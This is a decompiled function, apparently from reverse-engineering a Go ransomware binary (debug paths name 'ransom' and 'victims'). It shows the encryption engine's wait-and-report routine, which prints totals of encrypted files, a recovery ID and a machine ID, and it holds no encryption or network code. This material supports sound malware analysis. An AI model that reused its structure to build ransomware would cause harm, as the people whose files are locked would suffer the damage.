
/* WARNING: Unknown calling convention */
/* Name: main.(*EncryptionEngine).Wait
   Start: 004dbfa0
   End: 004dc360 */

void main___EncryptionEngine__Wait(main_EncryptionEngine *param_1)

{
  atomic_Int32_conflict *paVar1;
  sdword sVar2;
  undefined8 extraout_RAX;
  undefined8 extraout_RBX;
  int unaff_R14;
  main_EncryptionEngine *pmStack0000000000000008;
  runtime__type *local_98;
  undefined **local_90;
  runtime__type *local_88 [2];
  runtime__type *local_78 [2];
  runtime__type *local_68 [2];
  runtime__type *local_58 [2];
  runtime__type *local_48 [2];
  runtime__type *local_38 [2];
  code *local_28;
  sync_RWMutex *local_20;
  sync_WaitGroup *local_18;
  code **local_10;
  
  pmStack0000000000000008 = param_1;
                    /* /root/victims/ransom/daf/enc.go:664 */
  while (local_58 <= *(runtime__type ***)(unaff_R14 + 0x10)) {
                    /* /root/victims/ransom/daf/enc.go:664 */
    runtime_morestack_noctxt();
  }
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/sync/rwmutex.go#L72} */
                    /* /root/victims/ransom/daf/enc.go:664 */
                    /* /root/victims/ransom/daf/enc.go:666 */
                    /* /root/victims/ransom/daf/enc.go:669 */
  local_18 = &pmStack0000000000000008->fileWg;
                    /* /root/victims/ransom/daf/enc.go:666 */
  sync___WaitGroup__Wait(&pmStack0000000000000008->wg);
                    /* /root/victims/ransom/daf/enc.go:669 */
  sync___WaitGroup__Wait(local_18);
                    /* /root/victims/ransom/daf/enc.go:672 */
  runtime_closechan(pmStack0000000000000008->stopChan);
                    /* /root/victims/ransom/daf/enc.go:673 */
  runtime_closechan(pmStack0000000000000008->fileQueue);
                    /* /root/victims/ransom/daf/enc.go:676 */
                    /* /usr/local/go/src/sync/atomic/type.go:88 */
  LOCK();
  paVar1 = &(pmStack0000000000000008->statsMutex).readerCount;
  sVar2 = paVar1->v;
  paVar1->v = paVar1->v + 1;
  UNLOCK();
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/sync/rwmutex.go#L72} */
  if ((sdword)(sVar2 + 1) < 0) {
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/sync/rwmutex.go#L74} */
    sync_runtime_SemacquireRWMutexR(&(pmStack0000000000000008->statsMutex).readerSem,0,0);
                    /* /root/victims/ransom/daf/enc.go:677 */
  }
  local_28 = main___EncryptionEngine__Wait_deferwrap1;
  local_20 = &pmStack0000000000000008->statsMutex;
  local_10 = &local_28;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
                    /* /root/victims/ransom/daf/enc.go:679 */
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
  fmt_Fprintf(&go_itab__os_File_io_Writer,os_Stdout,"\n[*] ===== ENCRYPTION COMPLETE =====\n",0x25,0
              ,0,0);
                    /* /root/victims/ransom/daf/enc.go:680 */
  runtime_convT64((pmStack0000000000000008->stats).encryptedFiles);
  local_38[0] = &datatype_Int64_int64;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
  fmt_Fprintf(&go_itab__os_File_io_Writer,os_Stdout,"    Total files encrypted: %d\n",0x1e,local_38,
              1,1);
                    /* /root/victims/ransom/daf/enc.go:681 */
  main_formatBytes((pmStack0000000000000008->stats).encryptedBytes);
  runtime_convTstring(extraout_RAX,extraout_RBX);
  local_48[0] = &datatype_String_string;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
  fmt_Fprintf(&go_itab__os_File_io_Writer,os_Stdout,"    Total data encrypted: %s\n",0x1d,local_48,1
              ,1);
                    /* /root/victims/ransom/daf/enc.go:682 */
  runtime_convT64((pmStack0000000000000008->stats).skippedFiles);
  local_58[0] = &datatype_Int64_int64;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
  fmt_Fprintf(&go_itab__os_File_io_Writer,os_Stdout,"    Files skipped: %d\n",0x16,local_58,1,1);
                    /* /root/victims/ransom/daf/enc.go:683 */
  runtime_convT64((pmStack0000000000000008->stats).failedFiles);
  local_68[0] = &datatype_Int64_int64;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
  fmt_Fprintf(&go_itab__os_File_io_Writer,os_Stdout,"    Files failed: %d\n",0x15,local_68,1,1);
                    /* /root/victims/ransom/daf/enc.go:684 */
  runtime_convTstring((pmStack0000000000000008->keyManager->recoveryToken).__data,
                      (pmStack0000000000000008->keyManager->recoveryToken).__length);
  local_78[0] = &datatype_String_string;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
  fmt_Fprintf(&go_itab__os_File_io_Writer,os_Stdout,"    Recovery ID: %s\n",0x14,local_78,1,1);
                    /* /root/victims/ransom/daf/enc.go:685 */
  runtime_convTstring((pmStack0000000000000008->keyManager->machineID).__data,
                      (pmStack0000000000000008->keyManager->machineID).__length);
  local_88[0] = &datatype_String_string;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L233} */
  fmt_Fprintf(&go_itab__os_File_io_Writer,os_Stdout,"    Machine ID: %s\n",0x13,local_88,1,1);
                    /* /root/victims/ransom/daf/enc.go:686 */
  local_98 = &datatype_String_string;
  local_90 = &goss______________________________________55fa48;
                    /* {@url https://github.com/golang/go/blob/go1.24.2/src/fmt/print.go#L314} */
  fmt_Fprintln(&go_itab__os_File_io_Writer,os_Stdout,&local_98,1,1);
                    /* /root/victims/ransom/daf/enc.go:687 */
  (**local_10)();
  return;
}

